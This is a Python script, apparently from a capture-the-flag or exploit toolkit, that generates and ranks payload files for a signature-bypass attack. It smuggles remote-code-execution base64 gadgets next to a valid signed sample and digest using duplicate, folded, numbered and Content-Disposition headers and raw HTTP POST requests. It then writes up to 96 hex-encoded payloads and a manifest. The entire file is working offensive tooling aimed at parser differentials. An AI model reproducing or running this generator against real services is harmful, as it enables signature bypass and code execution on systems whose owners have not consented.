#!/usr/bin/env python3
"""Build a compact queue for RFC822/HTTP-style header parser differentials."""
from __future__ import annotations

import binascii
import hashlib
import importlib.util
import json
import re
import sys
import time
from pathlib import Path
from typing import Any

HERE = Path(__file__).resolve().parent
ORACLE = HERE / "live_logic_bypass_oracle.py"
OUT_ROOT = HERE / "inner-header-payloads"


def load_oracle():
    spec = importlib.util.spec_from_file_location("live_logic_bypass_oracle", ORACLE)
    mod = importlib.util.module_from_spec(spec)
    sys.modules[spec.name] = mod
    assert spec.loader is not None
    spec.loader.exec_module(mod)
    return mod


def safe(text: str) -> str:
    return re.sub(r"[^A-Za-z0-9_.-]+", "_", text)[:180]


def latest_b64_files() -> list[Path]:
    files: list[Path] = []
    for root_name in ("rce-gadget-output", "manual-minimal-gadget-output"):
        dirs = sorted((HERE / root_name).glob("*/remote_flag"))
        if dirs:
            files.extend(sorted(dirs[-1].glob("*.b64.txt")))
    if not files:
        raise SystemExit("no remote_flag b64 files found; run RCE gadget builders first")
    return files


def outer_hex(inner: bytes) -> bytes:
    return binascii.hexlify(inner)


def eol(style: str) -> bytes:
    return b"\r\n" if style == "crlf" else b"\n"


def header(name: bytes, value: bytes, sep: bytes) -> bytes:
    return name + b": " + value + sep


def folded_header(name: bytes, value: bytes, sep: bytes) -> bytes:
    return name + b":" + sep + b" " + value + sep


def disposition(name: bytes, value: bytes, sep: bytes) -> bytes:
    return b'Content-Disposition: form-data; name="' + name + b'"; value="' + value + b'"' + sep


def score(rec: dict[str, Any]) -> int:
    variant = str(rec.get("rce_variant", ""))
    pattern = str(rec.get("pattern", ""))
    value = 0
    if "subprocess_getoutput" in variant:
        value += 180
    if "flagonly" in variant:
        value += 120
    if "noeval" in variant:
        value += 90
    if "manual_noeval" in variant:
        value += 90
    if variant.startswith("p0_"):
        value += 70
    if "_state" in variant:
        value += 35
    if pattern in {"duplicate_headers_valid_then_rce", "folded_duplicate_valid_then_rce", "http_request_headers_valid_then_rce"}:
        value += 70
    if "rce_then_valid" in pattern:
        value += 35
    if "body_after_headers" in pattern or "content_disposition" in pattern:
        value += 25
    value -= int(rec.get("body_len", 0)) // 650
    return value


def feature_keys(rec: dict[str, Any]) -> list[str]:
    variant = str(rec.get("rce_variant", ""))
    return [
        f"pattern:{rec.get('pattern')}",
        f"fieldset:{rec.get('fieldset')}",
        f"line_ending:{rec.get('line_ending')}",
        "style:subprocess_getoutput" if "subprocess_getoutput" in variant else "",
        "style:manual" if "manual_noeval" in variant else "",
        "style:p0" if variant.startswith("p0_") else "",
        "style:state" if "_state" in variant else "",
        "style:flagonly" if "flagonly" in variant else "",
    ]


def make_records(line_ending: str, valid_b64: bytes, valid_digest: bytes, rce_b64: bytes) -> list[tuple[str, str, bytes]]:
    sep = eol(line_ending)
    blank = sep + sep
    fieldsets = [
        ("save_digest", b"Save", b"Digest"),
        ("payload_sig", b"Payload", b"Sig"),
        ("data_hash", b"Data", b"Hash"),
    ]
    rows: list[tuple[str, str, bytes]] = []
    for fieldset, payload_key, digest_key in fieldsets:
        valid_pair = header(payload_key, valid_b64, sep) + header(digest_key, valid_digest, sep)
        rce_pair = header(payload_key, rce_b64, sep) + header(digest_key, valid_digest, sep)
        folded_valid_pair = folded_header(payload_key, valid_b64, sep) + folded_header(digest_key, valid_digest, sep)
        folded_rce_pair = folded_header(payload_key, rce_b64, sep) + folded_header(digest_key, valid_digest, sep)
        rows.extend(
            [
                ("duplicate_headers_valid_then_rce", fieldset, valid_pair + rce_pair + sep),
                ("duplicate_headers_rce_then_valid", fieldset, rce_pair + valid_pair + sep),
                ("folded_duplicate_valid_then_rce", fieldset, folded_valid_pair + folded_rce_pair + sep),
                ("folded_duplicate_rce_then_valid", fieldset, folded_rce_pair + folded_valid_pair + sep),
                (
                    "numbered_headers_active_next",
                    fieldset,
                    header(payload_key + b"-0", valid_b64, sep)
                    + header(digest_key + b"-0", valid_digest, sep)
                    + header(payload_key + b"-1", rce_b64, sep)
                    + header(digest_key + b"-1", valid_digest, sep)
                    + header(b"Active", b"1", sep)
                    + sep,
                ),
                (
                    "numbered_headers_active_current",
                    fieldset,
                    header(payload_key + b"-1", rce_b64, sep)
                    + header(digest_key + b"-1", valid_digest, sep)
                    + header(payload_key + b"-0", valid_b64, sep)
                    + header(digest_key + b"-0", valid_digest, sep)
                    + header(b"Active", b"0", sep)
                    + sep,
                ),
                (
                    "content_disposition_valid_then_rce",
                    fieldset,
                    disposition(payload_key.lower(), valid_b64, sep)
                    + disposition(digest_key.lower(), valid_digest, sep)
                    + disposition(payload_key.lower(), rce_b64, sep)
                    + disposition(digest_key.lower(), valid_digest, sep)
                    + sep,
                ),
                (
                    "content_disposition_rce_then_valid",
                    fieldset,
                    disposition(payload_key.lower(), rce_b64, sep)
                    + disposition(digest_key.lower(), valid_digest, sep)
                    + disposition(payload_key.lower(), valid_b64, sep)
                    + disposition(digest_key.lower(), valid_digest, sep)
                    + sep,
                ),
                (
                    "http_request_headers_valid_then_rce",
                    fieldset,
                    b"POST /api/load HTTP/1.1"
                    + sep
                    + header(b"Host", b"cucumber-farm", sep)
                    + valid_pair
                    + rce_pair
                    + sep,
                ),
                (
                    "http_request_headers_rce_then_valid",
                    fieldset,
                    b"POST /api/load HTTP/1.1"
                    + sep
                    + header(b"Host", b"cucumber-farm", sep)
                    + rce_pair
                    + valid_pair
                    + sep,
                ),
            ]
        )
    rows.extend(
        [
            ("body_after_headers_valid_then_rce", "inner", header(b"Save", valid_b64 + valid_digest, sep) + blank + rce_b64 + valid_digest),
            ("body_after_headers_rce_then_valid", "inner", header(b"Save", rce_b64 + valid_digest, sep) + blank + valid_b64 + valid_digest),
            ("raw_inner_duplicate_headers_valid_then_rce", "inner", header(b"Inner", valid_b64 + valid_digest, sep) + header(b"Inner", rce_b64 + valid_digest, sep) + sep),
            ("raw_inner_duplicate_headers_rce_then_valid", "inner", header(b"Inner", rce_b64 + valid_digest, sep) + header(b"Inner", valid_b64 + valid_digest, sep) + sep),
        ]
    )
    return rows


def main() -> int:
    oracle = load_oracle()
    sample = oracle.SAMPLES[5]
    valid_b64 = sample["b64"].encode("ascii")
    valid_digest = sample["digest"].encode("ascii")

    candidates: list[dict[str, Any]] = []
    for variant_path in latest_b64_files():
        variant_name = variant_path.stem.replace(".b64", "")
        rce_b64 = variant_path.read_bytes().strip()
        for line_ending in ("lf", "crlf"):
            for pattern_name, fieldset, inner in make_records(line_ending, valid_b64, valid_digest, rce_b64):
                body = outer_hex(inner)
                candidates.append(
                    {
                        "label": safe(f"{len(candidates):05d}_{line_ending}_{pattern_name}_{fieldset}_{variant_name}.bak"),
                        "body": body,
                        "loader_target": "rce_inner_headers",
                        "rce_variant": variant_name,
                        "line_ending": line_ending,
                        "pattern": pattern_name,
                        "fieldset": fieldset,
                        "inner_len": len(inner),
                        "body_len": len(body),
                        "body_sha256": hashlib.sha256(body).hexdigest(),
                        "note": "valid signed sample and RCE base64 are encoded as repeated RFC822/HTTP-style headers, folded values, content-disposition values, or body-after-header records",
                    }
                )

    candidates.sort(key=lambda rec: (-score(rec), rec["body_len"], rec["label"]))
    selected: list[dict[str, Any]] = []
    covered = set()
    selected_hashes = set()
    required = {key for rec in candidates for key in feature_keys(rec) if key}
    for rec in candidates:
        rec_hash = rec["body_sha256"]
        if rec_hash in selected_hashes:
            continue
        gain = len({key for key in feature_keys(rec) if key and key not in covered})
        if gain or len(selected) < 64:
            selected.append(rec)
            selected_hashes.add(rec_hash)
            covered.update(key for key in feature_keys(rec) if key)
        if len(selected) >= 96 and covered >= required:
            break
    for rec in candidates:
        if len(selected) >= 96:
            break
        if rec["body_sha256"] in selected_hashes:
            continue
        selected.append(rec)
        selected_hashes.add(rec["body_sha256"])

    out_dir = OUT_ROOT / time.strftime("%Y%m%d-%H%M%S")
    payload_dir = out_dir / "payloads"
    payload_dir.mkdir(parents=True, exist_ok=True)
    manifest_rows = []
    for idx, rec in enumerate(selected, 1):
        dst = payload_dir / rec["label"]
        dst.write_bytes(rec.pop("body"))
        rec["selected_file"] = str(dst.relative_to(HERE))
        rec["inner_headers_rank"] = idx
        rec["inner_headers_score"] = score(rec)
        manifest_rows.append(rec)

    counts: dict[str, dict[str, int]] = {"patterns": {}, "fieldsets": {}, "line_endings": {}, "variants": {}}
    for rec in manifest_rows:
        for bucket, key in (
            ("patterns", str(rec.get("pattern"))),
            ("fieldsets", str(rec.get("fieldset"))),
            ("line_endings", str(rec.get("line_ending"))),
            ("variants", str(rec.get("rce_variant"))),
        ):
            counts[bucket][key] = counts[bucket].get(key, 0) + 1

    manifest = {
        "sample_id": sample["id"],
        "sample_digest": sample["digest"],
        "candidate_count": len(candidates),
        "selected_count": len(manifest_rows),
        "coverage_feature_count": len(covered),
        "required_feature_count": len(required),
        "counts": counts,
        "selected": manifest_rows,
    }
    (out_dir / "manifest.json").write_text(json.dumps(manifest, ensure_ascii=False, indent=2, sort_keys=True), encoding="utf-8")
    print(json.dumps(manifest, ensure_ascii=False, indent=2, sort_keys=True))
    return 0 if manifest_rows else 1


if __name__ == "__main__":
    raise SystemExit(main())
